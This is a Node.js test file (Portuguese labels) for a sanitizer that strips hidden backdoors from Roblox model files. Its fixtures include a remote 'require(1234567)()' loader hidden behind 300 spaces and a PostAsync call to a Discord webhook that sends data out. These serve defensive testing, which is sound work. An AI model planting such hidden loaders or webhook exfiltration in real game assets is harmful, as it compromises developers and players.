const test = require("node:test");
const assert = require("node:assert");
const { sanitizeBuffer, sanitizeFile } = require("../lib/sanitize");
const { parseRobloxFile } = require("../lib/rbx_format");
const { binaryScript, xmlItem, xmlModel } = require("./helpers");

const hidden = " ".repeat(300) + "require(1234567)()";
const sourceOf = buf => parseRobloxFile(buf).scripts[0].source.split("\n");

test("binário: só a linha escondida é comentada", () => {
  const r = sanitizeFile(binaryScript("local p = script.Parent\nprint(p.Name)\n" + hidden), "m.rbxm");
  assert.deepStrictEqual([r.ok, r.changed], [true, 1]);
  assert.deepStrictEqual(sourceOf(r.out), ["local p = script.Parent", "print(p.Name)", "-- [SANITIZED] removido: whitespace_hidden_code"]);
});

test("código legítimo antes do trecho escondido é mantido", () => {
  assert.match(sourceOf(sanitizeBuffer(binaryScript("warn('ok')" + hidden), {}).buf)[0], /^warn\('ok'\) -- \[SANITIZED\]/);
});

test("XML: mantém o resto do arquivo e lida com tags dentro do código", () => {
  const clean = xmlItem("ModuleScript", "Util", "return '</Item> & ok'");
  const r = sanitizeFile(xmlModel(clean, xmlItem("Script", "S", "--</ProtectedString>\nprint(1)\n" + hidden)), "m.rbxmx");
  assert.ok(r.ok);
  assert.ok(r.out.toString().includes(clean), "script limpo sai igual");
  assert.deepStrictEqual(parseRobloxFile(r.out).scripts[1].source.split("\n"), ["--</ProtectedString>", "print(1)", "-- [SANITIZED] removido: whitespace_hidden_code"]);
});

test("chamada em várias linhas é removida até o parêntese final", () => {
  const { buf } = sanitizeBuffer(binaryScript("print(1)\nrequire(\n1234567\n)()\nprint(2)"), {});
  const cut = "-- [SANITIZED] removido: require(1234567)";
  assert.deepStrictEqual(sourceOf(buf), ["print(1)", cut, cut, cut, "print(2)"]);
});

test("sem nada removível: arquivo igual e recusa explicada", () => {
  const clean = binaryScript("print('hello')");
  assert.ok(sanitizeBuffer(clean, {}).buf.equals(clean));
  const hook = sanitizeFile(binaryScript("h:PostAsync('https://discord.com/api/webhooks/1/x', d)"), "m.rbxm");
  assert.strictEqual(hook.ok, false);
  assert.match(hook.reasons[0], /decisão humana/);
});
